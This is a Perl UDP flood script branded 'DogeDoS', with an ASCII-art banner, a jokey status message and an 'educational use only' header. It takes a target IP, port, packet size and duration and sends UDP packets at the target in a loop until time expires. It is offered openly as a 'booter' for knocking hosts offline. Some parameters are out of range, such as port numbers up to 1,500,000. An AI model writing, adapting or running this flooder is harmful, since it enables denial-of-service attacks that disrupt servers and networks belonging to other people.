###FOR EDUCATIONAL USE ONLY
###TO PRESERVE PART OF INTERNET HISTORY 
#!/usr/bin/perl

##
# PwNy<----
##

use Socket;
use strict;

my ($ip,$port,$size,$time) = @ARGV;

my ($iaddr,$endtime,$psize,$pport);

$iaddr = inet_aton("$ip") or die "Cannot resolve hostname $ip\n";
$endtime = time() + ($time ? $time : 100);
socket(flood, PF_INET, SOCK_DGRAM, 17);

print <<EOTEXT;

============================================================
=                                                          =
= 8888b.   dP"Yb   dP""b8 888888                           =
=  8I  Yb dP   Yb dP   `" 88__                             =
=  8I  dY Yb   dP Yb  "88 88""                             =
= 8888Y"   YbodP   YboodP 888888                           =
=  888888 88      dP"Yb   dP"Yb  8888b.  88 88b 88  dP""b8 =
=  88__   88     dP   Yb dP   Yb  8I  Yb 88 88Yb88 dP   `" =
=  88""   88  .o Yb   dP Yb   dP  8I  dY 88 88 Y88 Yb  "88 =
=  88     88ood8  YbodP   YbodP  8888Y"  88 88  Y8  YboodP =
=                                                          = 
=                                                          =
=                                                          =
=                    Coded By Doge™                        =
=                                                          =
=                                                          =
============================================================



 
  
 Welcome to DogeDoS c: - Hold tight as the flooder starts up. 
Much DoS Coded by : Doge
If You don't have my permission to use this, then leave. (╯°□°）╯︵ ┻━┻ 

EOTEXT

print "~DogeDDoS Status : On ~ $ip " . ($port ? $port : "random") . " 
DDoS'D with" .
  ($size ? "$size-byte" : "THIS BOOTER DOESN'T WORK ::c :O SHIT CALL 911 HIS MODEM IS ON FIRE!!") . " 
~Doge~ ~Hope you enjoy my booter. ~ " .
  ($time ? " for $time seconds" : "") . "\n";
print "Break with Ctrl-C\n" unless $time;

for (;time() <= $endtime;) {
  $psize = $size ? $size : int(rand(1500000-64)+64) ;
  $pport = $port ? $port : int(rand(1500000))+1;

  send(flood, pack("a$psize","flood"), 0, pack_sockaddr_in($pport, 
$iaddr));}
